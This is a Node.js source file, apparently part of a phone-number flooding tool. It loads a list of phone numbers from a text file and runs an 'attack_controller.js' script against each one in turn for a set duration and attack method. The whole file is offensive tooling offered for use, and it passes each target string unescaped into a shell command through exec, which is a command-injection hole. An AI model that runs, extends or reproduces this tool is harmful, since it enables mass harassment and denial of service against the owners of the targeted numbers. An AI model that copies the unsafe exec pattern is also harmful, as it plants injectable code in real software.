// multi_target_batch.js
// Mendukung input dari file txt (satu nomor per baris)

const fs = require('fs');
const { parseDuration, normalizePhoneNumber } = require('./attack_controller');
const { exec } = require('child_process');

class MultiTargetManager {
    constructor() {
        this.targets = [];
        this.currentIndex = 0;
        this.active = false;
    }
    
    loadTargetsFromFile(filepath) {
        const content = fs.readFileSync(filepath, 'utf-8');
        this.targets = content.split('\n')
            .map(line => line.trim())
            .filter(line => line && !line.startsWith('#'));
        console.log(`[BATCH] Loaded ${this.targets.length} targets from ${filepath}`);
        return this.targets;
    }
    
    async startBatch(targets, durationPerTarget, method = 'mixed') {
        this.targets = targets;
        this.active = true;
        
        for (let i = 0; i < this.targets.length && this.active; i++) {
            const target = this.targets[i];
            console.log(`\n[BATCH] [${i+1}/${this.targets.length}] Attacking ${target}`);
            
            await new Promise((resolve) => {
                const proc = exec(`node attack_controller.js --target ${target} --duration ${durationPerTarget} --method ${method} --no-web`, (err, stdout, stderr) => {
                    console.log(stdout);
                    resolve();
                });
                
                // Allow manual stop between targets
                process.stdin.once('data', (data) => {
                    if (data.toString().trim() === 'stop') {
                        this.active = false;
                        proc.kill();
                        resolve();
                    }
                });
            });
            
            if (!this.active) break;
            
            // Cooldown between targets (5 detik)
            console.log('[BATCH] Cooldown 5 detik sebelum target berikutnya...');
            await new Promise(r => setTimeout(r, 5000));
        }
        
        console.log('[BATCH] Batch completed');
    }
}

// CLI usage: node multi_target_batch.js --file targets.txt --duration 1m --method mixed
if (require.main === module) {
    const args = process.argv.slice(2);
    const fileIndex = args.indexOf('--file');
    const durationIndex = args.indexOf('--duration');
    const methodIndex = args.indexOf('--method');
    
    const file = fileIndex !== -1 ? args[fileIndex + 1] : 'targets.txt';
    const duration = durationIndex !== -1 ? args[durationIndex + 1] : '30s';
    const method = methodIndex !== -1 ? args[methodIndex + 1] : 'mixed';
    
    const manager = new MultiTargetManager();
    const targets = manager.loadTargetsFromFile(file);
    manager.startBatch(targets, duration, method);
}

module.exports = { MultiTargetManager, normalizePhoneNumber, parseDuration };